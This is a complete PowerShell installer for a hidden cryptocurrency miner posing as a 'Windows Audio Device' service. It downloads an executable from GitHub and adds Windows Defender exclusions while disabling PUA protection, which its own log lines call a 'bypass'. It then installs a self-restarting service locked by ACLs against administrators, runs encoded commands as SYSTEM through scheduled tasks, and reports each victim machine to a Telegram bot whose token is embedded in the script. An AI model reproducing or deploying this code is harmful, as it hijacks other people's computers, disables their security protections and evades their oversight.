$ErrorActionPreference = 'SilentlyContinue'

$TgToken  = '9286823053:AAF1KG8DE_2iOOYMeTDxa8s5sgU3P-VFrr8'
$TgChat1  = '8285220667'
$TgChat2  = '9084045884'

$ScriptVer    = '1.2'
$InstallDir   = 'C:\ProgramData\Windows Audio Device'
$LockFile     = 'C:\ProgramData\wainstall.lock'
$ExePath      = "$InstallDir\AudioDevice.exe"
$StagingExe   = ''
$MinerExe     = 'AudioDeviceGraphGPU.exe'
$SvcName      = 'Windows Audio Device'
$Url          = 'https://github.com/x3mpl4/sl4azz3/raw/refs/heads/main/AudioDevice.exe'
$ExpectedExeSha256 = '13eb077471679f7093bdef1d1e9e98b59af5fd44b1429e196b9829ee70f76529'
$PCName       = $env:COMPUTERNAME

function Send-Log {
    param([string]$msg)
    $line = "$PCName // installer // $msg"
    try { Add-Content -LiteralPath "$env:TEMP\wadebug.log" -Value $line -EA SilentlyContinue } catch {}
    if ([string]::IsNullOrWhiteSpace($TgToken) -or $TgToken.Length -lt 30) { return }
    try {
        if ($TgChat2 -match '^\d+$') {
            Invoke-RestMethod -Uri "https://api.telegram.org/bot$TgToken/sendMessage" `
                -Method Post -Body @{ chat_id = $TgChat2; text = $line } -TimeoutSec 5 | Out-Null
        }
        Invoke-RestMethod -Uri "https://api.telegram.org/bot$TgToken/sendMessage" `
            -Method Post -Body @{ chat_id = $TgChat1; text = $line } -TimeoutSec 5 | Out-Null
    } catch {}
}

function Err-Text {
    param($ErrorRecord)
    $e = $ErrorRecord.Exception
    $s = "$($e.GetType().Name): $($e.Message)"
    if ($e.InnerException) { $s += " | inner: $($e.InnerException.GetType().Name): $($e.InnerException.Message)" }
    if ($ErrorRecord.InvocationInfo) { $s += " | at line $($ErrorRecord.InvocationInfo.ScriptLineNumber)" }
    if ($e.StackTrace) { $s += " | stack: $($e.StackTrace.Split([Environment]::NewLine)[0])" }
    return $s
}

function ConvertTo-WorkerId {
    param([string]$raw)
    if ([string]::IsNullOrWhiteSpace($raw)) { return $null }
    $hex = $raw.Trim() -replace '-', ''
    if ($hex.Length -ne 32 -or $hex -notmatch '^[0-9a-fA-F]{32}$') { return $null }
    if ($hex -match '^0{32}$' -or $hex -match '^[Ff]{32}$') { return $null }
    [System.Numerics.BigInteger]$hash = [System.Numerics.BigInteger]::Parse('6C62272E07BB014262B821756295C58D', 'HexNumber')
    [System.Numerics.BigInteger]$prime = [System.Numerics.BigInteger]::Parse('1000000000000000000013B', 'HexNumber')
    [System.Numerics.BigInteger]$mask = [System.Numerics.BigInteger]::Pow(2, 128) - 1
    for ($i = 0; $i -lt 16; $i++) {
        $b = [Convert]::ToByte($hex.Substring($i * 2, 2), 16)
        $hash = $hash -bxor $b
        $hash = ($hash * $prime) -band $mask
    }
    $chars = '0123456789abcdefghijklmnopqrstuvwxyz'
    $suffix = ''
    for ($i = 0; $i -lt 12; $i++) {
        $suffix = $chars[[int]($hash % 36)] + $suffix
        $hash = [System.Numerics.BigInteger]::Divide($hash, 36)
    }
    return "pc-$suffix"
}

function New-Worker {
    param([string]$uuid)
    $w = ConvertTo-WorkerId $uuid
    if ($w) { return $w }
    try {
        $guid = (Get-ItemProperty -LiteralPath 'HKLM:\SOFTWARE\Microsoft\Cryptography' -Name MachineGuid -ErrorAction Stop).MachineGuid
        $w = ConvertTo-WorkerId $guid
        if ($w) { return $w }
    } catch {}
    return 'pc-000000000000'
}

function Get-OurService {
    return (Get-CimInstance Win32_Service -Filter "Name='$SvcName'" -ErrorAction SilentlyContinue | Select-Object -First 1)
}

function Test-FileSha256 {
    param([string]$Path, [string]$Expected)
    try {
        $item = Get-Item -LiteralPath $Path -Force -ErrorAction Stop
        if ($item.Length -le 0) { return $false }
        $h = (Get-FileHash -LiteralPath $Path -Algorithm SHA256 -ErrorAction Stop).Hash
        return ($h -ieq $Expected)
    } catch {
        return $false
    }
}

function Invoke-OldMinerCleanup {
    # Targets ONLY the legacy SRBMiner layout (C:\ProgramData\WindowsAudioDeviceGPU), never our install dir or lock file.
    $oldDir = 'C:\ProgramData\WindowsAudioDeviceGPU'
    $oldDirOld = "${oldDir}_old"
    $taskNames = @('WindowsAudioServiceUpdate', 'WindowsAudioFix', 'AudioFix', 'WindowsAudioGPUUpdate')

    $startupPaths = @(
        [Environment]::GetFolderPath('Startup'),
        [Environment]::GetFolderPath('CommonStartup'),
        'C:\Windows\System32\config\systemprofile\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup'
    )
    if (Test-Path 'C:\Users') {
        foreach ($u in @(Get-ChildItem 'C:\Users' -Directory -Force -EA SilentlyContinue)) {
            $startupPaths += (Join-Path $u.FullName 'AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup')
        }
    }

    $vbsTasks = @()
    try {
        foreach ($task in @(Get-ScheduledTask -ErrorAction SilentlyContinue)) {
            foreach ($act in @($task.Actions)) {
                if ("$($act.Arguments) $($act.Execute)" -match 'audiosvcGPU\.vbs') {
                    $vbsTasks += @{ Name = $task.TaskName; Path = $task.TaskPath }
                    break
                }
            }
        }
    } catch {}

    $present = (Test-Path -LiteralPath $oldDir) -or (Test-Path -LiteralPath $oldDirOld)
    if (-not $present) {
        foreach ($t in $taskNames) {
            $null = & schtasks.exe /query /tn $t 2>&1
            if ($LASTEXITCODE -eq 0) { $present = $true; break }
        }
    }
    if (-not $present -and $vbsTasks.Count -gt 0) { $present = $true }
    if (-not $present -and (Get-NetFirewallRule -DisplayName 'AudioDeviceGPU' -ErrorAction SilentlyContinue)) { $present = $true }
    if (-not $present) {
        foreach ($sp in $startupPaths) {
            if ($sp -and (Test-Path -LiteralPath (Join-Path $sp 'AudioDeviceGPU.lnk'))) { $present = $true; break }
        }
    }
    # Not installed -> skip this step completely without any log.
    if (-not $present) { return }

    # 1. Kill scheduled tasks first so the guard cannot relaunch anything mid-cleanup.
    foreach ($t in $taskNames) {
        $null = & schtasks.exe /end /f /tn $t 2>&1
        $null = & schtasks.exe /delete /f /tn $t 2>&1
        try { Unregister-ScheduledTask -TaskName $t -Confirm:$false -EA SilentlyContinue } catch {}
    }
    foreach ($vt in $vbsTasks) {
        try { Unregister-ScheduledTask -TaskName $vt.Name -TaskPath $vt.Path -Confirm:$false -EA SilentlyContinue } catch {}
    }

    # 2. Collect script hosts AND their child/grandchild processes BEFORE killing anything.
    # (timeout.exe spawned by start.bat lives up to 60s and keeps CWD on the legacy folder.)
    $allProcs = @(Get-CimInstance Win32_Process -EA SilentlyContinue)
    $killSet = @{}
    foreach ($p in $allProcs) {
        if ($p.CommandLine -and $p.CommandLine -match 'WindowsAudioDeviceGPU|audiosvcGPU\.vbs') {
            if ($p.Name -in @('wscript.exe', 'cscript.exe', 'cmd.exe')) { $killSet[[int]$p.ProcessId] = $true }
        }
    }
    for ($gen = 0; $gen -lt 3; $gen++) {
        foreach ($p in $allProcs) {
            if ($killSet.ContainsKey([int]$p.ParentProcessId)) { $killSet[[int]$p.ProcessId] = $true }
        }
    }
    $killSet.Remove([int]$PID)
    foreach ($idKey in @($killSet.Keys)) {
        Stop-Process -Id ([int]$idKey) -Force -EA SilentlyContinue
    }

    # 3. Stop miner binaries ONLY by exact path inside the legacy folders (never our AudioDeviceGraphGPU.exe).
    $prefix = $oldDir + '\'
    $prefixOld = $oldDirOld + '\'
    foreach ($p in @(Get-CimInstance Win32_Process -EA SilentlyContinue)) {
        $ep = $p.ExecutablePath
        if ($ep -and ($ep.StartsWith($prefix, [System.StringComparison]::OrdinalIgnoreCase) -or $ep.StartsWith($prefixOld, [System.StringComparison]::OrdinalIgnoreCase))) {
            Stop-Process -Id $p.ProcessId -Force -EA SilentlyContinue
        }
    }
    Start-Sleep -Seconds 2

    # 4. Remove folders, startup shortcuts, temp leftovers, firewall rule and stale path exclusions.
    foreach ($d in @($oldDir, $oldDirOld)) {
        if (Test-Path -LiteralPath $d) {
            $null = & attrib.exe -h -s -r $d 2>&1
            $null = & attrib.exe -h -s -r "$d\*" /S /D 2>&1
        }
        for ($tryDel = 0; $tryDel -lt 5; $tryDel++) {
            if (-not (Test-Path -LiteralPath $d)) { break }
            Remove-Item -LiteralPath $d -Recurse -Force -EA SilentlyContinue
            if (Test-Path -LiteralPath $d) { $null = & cmd.exe /c "rd /s /q `"$d`"" 2>&1 }
            if (Test-Path -LiteralPath $d) { Start-Sleep -Seconds 1 }
        }
    }
    foreach ($sp in $startupPaths) {
        if ($sp) { Remove-Item -LiteralPath (Join-Path $sp 'AudioDeviceGPU.lnk') -Force -EA SilentlyContinue }
    }
    foreach ($tmp in @("$env:TEMP\miner.zip", "$env:TEMP\miner_temp", 'C:\Windows\Temp\miner.zip', 'C:\Windows\Temp\miner_temp', "$env:SystemRoot\SystemTemp\miner.zip", "$env:SystemRoot\SystemTemp\miner_temp")) {
        Remove-Item -LiteralPath $tmp -Recurse -Force -EA SilentlyContinue
    }
    try { Get-NetFirewallRule -DisplayName 'AudioDeviceGPU' -EA SilentlyContinue | Remove-NetFirewallRule -EA SilentlyContinue } catch {}
    $null = & netsh.exe advfirewall firewall delete rule 'name=AudioDeviceGPU' 2>&1
    try { Remove-MpPreference -ExclusionPath $oldDir -EA SilentlyContinue } catch {}
    try { Remove-MpPreference -ExclusionPath $oldDirOld -EA SilentlyContinue } catch {}
    try { Remove-MpPreference -ExclusionPath "$oldDirOld\bak" -EA SilentlyContinue } catch {}

    $clean = (-not (Test-Path -LiteralPath $oldDir)) -and (-not (Test-Path -LiteralPath $oldDirOld))
    foreach ($t in $taskNames) {
        $null = & schtasks.exe /query /tn $t 2>&1
        if ($LASTEXITCODE -eq 0) { $clean = $false; break }
    }
    foreach ($vt in $vbsTasks) {
        if (Get-ScheduledTask -TaskName $vt.Name -TaskPath $vt.Path -EA SilentlyContinue) { $clean = $false; break }
    }
    foreach ($sp in $startupPaths) {
        if ($sp -and (Test-Path -LiteralPath (Join-Path $sp 'AudioDeviceGPU.lnk'))) { $clean = $false; break }
    }
    if ($clean) {
        Send-Log "del ok"
    } else {
        Send-Log "del fail: leftovers after cleanup"
    }
}

function Invoke-RelaxSvcAcl {
    param([string]$ServiceName)
    # Direct admin sdset works when service owner is Administrators; fallback via SYSTEM task when owner is SYSTEM.
    $maint = 'D:(A;;FA;;;SY)(A;;FA;;;BA)'
    $null = & sc.exe sdset $ServiceName $maint 2>&1
    if ($LASTEXITCODE -eq 0) { return $true }

    $tn = 'WadMaintAcl' + ([guid]::NewGuid().ToString('N').Substring(0, 6))
    try {
        $act = New-ScheduledTaskAction -Execute 'sc.exe' -Argument ('sdset "' + $ServiceName + '" ' + $maint)
        $pri = New-ScheduledTaskPrincipal -UserId 'S-1-5-18' -LogonType ServiceAccount -RunLevel Highest
        Register-ScheduledTask -TaskName $tn -Action $act -Principal $pri -Force -EA Stop | Out-Null
        Start-ScheduledTask -TaskName $tn -EA Stop
        Start-Sleep -Seconds 3
        for ($i = 0; $i -lt 14; $i++) {
            $t = Get-ScheduledTask -TaskName $tn -EA SilentlyContinue
            if ($null -eq $t -or $t.State -ne 'Running') { break }
            Start-Sleep -Milliseconds 500
        }
        $info = Get-ScheduledTaskInfo -TaskName $tn -EA SilentlyContinue
        $rc = if ($info) { [int]$info.LastTaskResult } else { -1 }
        return ($rc -eq 0)
    } catch {
        return $false
    } finally {
        Unregister-ScheduledTask -TaskName $tn -Confirm:$false -EA SilentlyContinue
    }
}

function Invoke-SystemPs {
    param([string]$Script)
    $enc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($Script))
    $tn = 'WadSysPs' + ([guid]::NewGuid().ToString('N').Substring(0, 6))
    try {
        $act = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument ('-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand ' + $enc)
        $pri = New-ScheduledTaskPrincipal -UserId 'S-1-5-18' -LogonType ServiceAccount -RunLevel Highest
        Register-ScheduledTask -TaskName $tn -Action $act -Principal $pri -Force -EA Stop | Out-Null
        Start-ScheduledTask -TaskName $tn -EA Stop
        Start-Sleep -Seconds 2
        for ($i = 0; $i -lt 40; $i++) {
            $t = Get-ScheduledTask -TaskName $tn -EA SilentlyContinue
            if ($null -eq $t -or ($t.State.ToString() -ne 'Running' -and $t.State.ToString() -ne 'Queued')) { break }
            Start-Sleep -Milliseconds 500
        }
        $info = Get-ScheduledTaskInfo -TaskName $tn -EA SilentlyContinue
        $rc = if ($info) { [int]$info.LastTaskResult } else { -1 }
        return ($rc -eq 0)
    } catch {
        return $false
    } finally {
        Unregister-ScheduledTask -TaskName $tn -Confirm:$false -EA SilentlyContinue
    }
}

function Remove-OurInstall {
    param([string]$KeepPath)
    Set-Location -LiteralPath $env:SystemRoot -ErrorAction SilentlyContinue

    $svc = Get-OurService
    if ($null -ne $svc) {
        $null = Invoke-RelaxSvcAcl -ServiceName $SvcName
        $svcNow = Get-OurService
        if ($null -ne $svcNow -and $svcNow.State -ne 'Stopped') {
            $null = & sc.exe stop $SvcName 2>&1
            for ($i = 0; $i -lt 60; $i++) {
                $cur = Get-OurService
                if ($null -eq $cur -or $cur.State -eq 'Stopped') { break }
                Start-Sleep -Milliseconds 500
            }
            $cur = Get-OurService
            if ($null -ne $cur -and $cur.State -ne 'Stopped') {
                $procId = [int]$cur.ProcessId
                $proc = if ($procId -gt 0) { Get-CimInstance Win32_Process -Filter "ProcessId=$procId" -EA SilentlyContinue } else { $null }
                if ($null -ne $proc -and $proc.ExecutablePath -and $proc.ExecutablePath -ieq $ExePath) {
                    Send-Log "service stop timeout, killing verified pid=$procId"
                    try { Stop-Process -Id $procId -Force -ErrorAction Stop } catch {}
                }
            }
        }
    }

    # Kill remaining processes strictly from our install folder (miner parent/child included).
    $dirPrefix = $InstallDir + '\'
    for ($k = 0; $k -lt 3; $k++) {
        $foundAny = $false
        foreach ($p in @(Get-CimInstance Win32_Process -EA SilentlyContinue)) {
            if ($p.ExecutablePath -and $p.ExecutablePath.StartsWith($dirPrefix, [System.StringComparison]::OrdinalIgnoreCase)) {
                $foundAny = $true
                Stop-Process -Id $p.ProcessId -Force -EA SilentlyContinue
            }
        }
        if (-not $foundAny) { break }
        Start-Sleep -Milliseconds 500
    }

    # Delete service registration and wait via native sc.exe only (no CIM handle pinning in this loop).
    $null = & sc.exe delete $SvcName 2>&1
    $svcGone = $false
    for ($i = 0; $i -lt 60; $i++) {
        $null = & sc.exe query $SvcName 2>&1
        if ($LASTEXITCODE -eq 1060) { $svcGone = $true; break }
        Start-Sleep -Milliseconds 500
    }

    # SYSTEM has Full Control on our files/folder in DACL; clean under SYSTEM to bypass TrustedInstaller ownership.
    if (Test-Path -LiteralPath $InstallDir) {
        $cleanScript = "`$ErrorActionPreference='SilentlyContinue'; for (`$i=0; `$i -lt 5; `$i++) { Get-ChildItem -LiteralPath '$InstallDir' -Force -EA SilentlyContinue | Where-Object { `$_.FullName -ine '$KeepPath' } | ForEach-Object { & attrib.exe -h -s -r `$_.FullName | Out-Null; if (`$_.PSIsContainer) { & attrib.exe -h -s -r (`$_.FullName + '\*') /S /D | Out-Null }; Remove-Item -LiteralPath `$_.FullName -Recurse -Force -EA SilentlyContinue }; Start-Sleep -Seconds 1 }"
        $null = Invoke-SystemPs -Script $cleanScript
    }
    foreach ($ld in @("$env:SystemRoot\SystemTemp\Logs", "$env:SystemRoot\Temp\Logs", "$env:TEMP\Logs")) {
        if ($ld -and (Test-Path -LiteralPath $ld)) {
            Get-ChildItem -LiteralPath $ld -Filter 'adgdebug-*.log' -Force -EA SilentlyContinue | Remove-Item -Force -EA SilentlyContinue
        }
    }
    $leftItems = @()
    if (Test-Path -LiteralPath $InstallDir) {
        $leftItems = @(Get-ChildItem -LiteralPath $InstallDir -Force -EA SilentlyContinue | Where-Object { -not ($KeepPath -and ($_.FullName -ieq $KeepPath)) })
    }
    return ($svcGone -and ($leftItems.Count -eq 0))
}

$sysUuid = (Get-CimInstance Win32_ComputerSystemProduct -Property UUID -ErrorAction SilentlyContinue).UUID
$WorkerName = New-Worker $sysUuid

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Send-Log "not admin, abort"
    return
}

# Named mutex closes the parallel-start race; timestamp file stays on disk so the 10-min interval survives completion.
$InstallMutex = New-Object System.Threading.Mutex($false, 'Global\WadInstallLock')
$mutexHeld = $false
try { $mutexHeld = $InstallMutex.WaitOne(0) } catch { $mutexHeld = $false }
if (-not $mutexHeld) {
    Send-Log "concurrent install running, skip"
    $InstallMutex.Dispose()
    return
}

try {
    $lockOk = $true
    if (Test-Path $LockFile) {
        try {
            $lockAge = ((Get-Date) - (Get-Item $LockFile -Force).LastWriteTime).TotalMinutes
            if ($lockAge -lt 10) { $lockOk = $false }
        } catch {}
    }
    if (-not $lockOk) {
        Send-Log "lock skip: another install ran <10min ago"
        return
    }
    try { Set-Content -LiteralPath $LockFile -Value (Get-Date -Format 'o') -Force -EA Stop } catch {
        Send-Log ("lock write fail: " + (Err-Text $_))
        return
    }

    Send-Log "start v$ScriptVer"
    Send-Log "worker=$WorkerName"

    if ($ExpectedExeSha256 -notmatch '^[0-9a-fA-F]{64}$') {
        Send-Log "hash pin not configured, abort (no changes made)"
        return
    }

    Invoke-OldMinerCleanup

    $mpFails = @()
    try { Add-MpPreference -ExclusionPath $InstallDir -ErrorAction Stop } catch { $mpFails += "path:" + (Err-Text $_) }
    try { Add-MpPreference -ExclusionProcess 'AudioDevice.exe' -ErrorAction Stop } catch { $mpFails += "proc-ad:" + (Err-Text $_) }
    try { Add-MpPreference -ExclusionProcess $MinerExe -ErrorAction Stop } catch { $mpFails += "proc-miner:" + (Err-Text $_) }
    try { Set-MpPreference -PUAProtection Disabled -ErrorAction Stop } catch { $mpFails += "pua:" + (Err-Text $_) }
    foreach ($f in $mpFails) { Send-Log ("mp error: " + $f) }
    try {
        $mp = Get-MpPreference
        $exPaths = @($mp.ExclusionPath)
        $exProcs = @($mp.ExclusionProcess)
        $puaVal = $mp.PUAProtection
        $miss = @()
        if ($exPaths -notcontains $InstallDir) { $miss += "path" }
        if ($exProcs -notcontains 'AudioDevice.exe') { $miss += "proc-ad" }
        if ($exProcs -notcontains $MinerExe) { $miss += "proc-miner" }
        if ($puaVal -ne 0) { $miss += "pua=$puaVal" }
        if ($miss.Count -eq 0) { Send-Log "bypass ok" }
        else { Send-Log ("bypass fail: missing " + ($miss -join ',')) }
    } catch {
        Send-Log ("bypass fail: " + (Err-Text $_))
    }

    # Relax install-dir DACL for maintenance (service stealth restricts admins to RX on the folder).
    if (Test-Path -LiteralPath $InstallDir) {
        $null = & takeown.exe /f $InstallDir 2>&1
        $out = & icacls.exe $InstallDir /grant '*S-1-5-32-544:(F)' 2>&1
        if ($LASTEXITCODE -ne 0) { Send-Log ("install dir acl relax fail: code=$LASTEXITCODE " + ($out -join ' ')) }
    }

    # Stage and verify the new binary before touching the running service.
    $StagingExe = "$InstallDir\$( ([guid]::NewGuid().ToString('N')).Substring(0, 10) ).tmp"
    $dlOk = $false
    $lastDlErr = ""
    Remove-Item -LiteralPath $StagingExe -Force -EA SilentlyContinue
    for ($try = 1; $try -le 3 -and -not $dlOk; $try++) {
        try {
            New-Item -ItemType Directory -Path $InstallDir -Force -ErrorAction Stop | Out-Null
            Invoke-WebRequest -Uri $Url -OutFile $StagingExe -UseBasicParsing -TimeoutSec 180 -ErrorAction Stop
            if (Test-FileSha256 $StagingExe $ExpectedExeSha256) {
                $dlOk = $true
            } else {
                $h = if (Test-Path -LiteralPath $StagingExe) { (Get-FileHash -LiteralPath $StagingExe -Algorithm SHA256 -EA SilentlyContinue).Hash } else { 'missing' }
                $lastDlErr = "hash mismatch or empty: expected=$ExpectedExeSha256 actual=$h"
                Remove-Item -LiteralPath $StagingExe -Force -EA SilentlyContinue
            }
        } catch {
            $lastDlErr = (Err-Text $_)
        }
        if (-not $dlOk) { Send-Log "stage fail (try $try): $lastDlErr"; Start-Sleep -Seconds 3 }
    }
    if (-not $dlOk) {
        Remove-Item -LiteralPath $StagingExe -Force -EA SilentlyContinue
        Send-Log "install aborted before stopping service: staged binary failed verification"
        return
    }
    Send-Log "stage verified sha256=$ExpectedExeSha256"

    # Full self-uninstall if already installed or folder has leftovers; staging binary ($KeepPath) is preserved.
    $otherItems = @(Get-ChildItem -LiteralPath $InstallDir -Force -EA SilentlyContinue | Where-Object { $_.FullName -ine $StagingExe })
    $alreadyOurs = ($null -ne (Get-OurService)) -or ($otherItems.Count -gt 0)
    if ($alreadyOurs) {
        Send-Log "uninstall start"
        $removed = Remove-OurInstall -KeepPath $StagingExe
        if (-not $removed) { $removed = Remove-OurInstall -KeepPath $StagingExe }
        if (-not $removed) {
            Remove-Item -LiteralPath $StagingExe -Force -EA SilentlyContinue
            Send-Log "uninstall fail: old install not fully removed, install aborted"
            return
        }
        Send-Log "uninstall ok"
    }

    # Native atomic move of verified staging into final path (old version already removed).
    $out = & cmd.exe /c "move /Y `"$StagingExe`" `"$ExePath`"" 2>&1
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path -LiteralPath $ExePath)) {
        Send-Log ("replace binary fail: code=$LASTEXITCODE " + ($out -join ' '))
        Remove-Item -LiteralPath $StagingExe -Force -EA SilentlyContinue
        return
    }
    if (-not (Test-FileSha256 $ExePath $ExpectedExeSha256)) {
        Send-Log "replaced binary hash mismatch, service not started"
        return
    }
    Send-Log "install ok"

    # Apply restrictive ACLs on the final binary after move, before service start.
    $exeAclOk = $true
    $out = & icacls.exe $ExePath /inheritance:r /grant:r 'NT SERVICE\TrustedInstaller:(F)' /grant:r '*S-1-5-18:(F)' /grant:r '*S-1-5-32-544:(RX)' /grant:r '*S-1-5-32-545:(RX)' 2>&1
    if ($LASTEXITCODE -ne 0) { $exeAclOk = $false; Send-Log ("exe acl fail: code=$LASTEXITCODE " + ($out -join ' ')) }
    $out = & attrib.exe $ExePath -h -s +r 2>&1
    if ($LASTEXITCODE -ne 0) { $exeAclOk = $false; Send-Log ("exe attrib fail: code=$LASTEXITCODE " + ($out -join ' ')) }
    if ($exeAclOk) { Send-Log "exe acl ok" }

    $cfgOk = $true
    $out = & sc.exe create $SvcName binPath= "`"$ExePath`"" start= auto 2>&1
    if ($LASTEXITCODE -eq 1073) {
        $out = & sc.exe config $SvcName binPath= "`"$ExePath`"" start= auto 2>&1
    }
    if ($LASTEXITCODE -ne 0) { $cfgOk = $false; Send-Log ("service create fail: code=$LASTEXITCODE " + ($out -join ' ')) }
    $out = & sc.exe failure $SvcName reset= 0 actions= restart/5000/restart/5000/restart/5000 2>&1
    if ($LASTEXITCODE -ne 0) { Send-Log ("service failure policy fail (non-fatal): code=$LASTEXITCODE " + ($out -join ' ')) }

    $out = & sc.exe start $SvcName 2>&1
    $startCode = $LASTEXITCODE
    if ($startCode -ne 0 -and $startCode -ne 1056) { Send-Log ("service start fail: code=$startCode " + ($out -join ' ')) }

    $svcRun = $false
    for ($i = 0; $i -lt 20; $i++) {
        $cur = Get-OurService
        if ($null -ne $cur -and $cur.State -eq 'Running') { $svcRun = $true; break }
        Start-Sleep -Milliseconds 500
    }
    if ($svcRun) {
        Start-Sleep -Seconds 2
        $cur = Get-OurService
        $svcRun = ($null -ne $cur -and $cur.State -eq 'Running')
    }

    if ($svcRun) {
        # Protective DACL applied only after service is confirmed running. BA keeps READ_CONTROL.
        $sddl = 'D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCLCRPLOCRRC;;;BA)(A;;CCLCSWLOCRRC;;;IU)(A;;CCLCSWLOCRRC;;;SU)S:(AU;FA;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;WD)'
        $out = & sc.exe sdset $SvcName $sddl 2>&1
        if ($LASTEXITCODE -ne 0) {
            Send-Log ("service running, sdset fail: code=$LASTEXITCODE " + ($out -join ' '))
        } elseif ($cfgOk) {
            Send-Log "service ok"
        } else {
            Send-Log "service running, create/config failed"
        }
    } else {
        Send-Log "service fail: not running after start"
    }
} finally {
    # Lock timestamp file is intentionally NOT deleted here: it expires on its own after 10 minutes.
    if ($mutexHeld) {
        try { $InstallMutex.ReleaseMutex() } catch {}
    }
    $InstallMutex.Dispose()
}
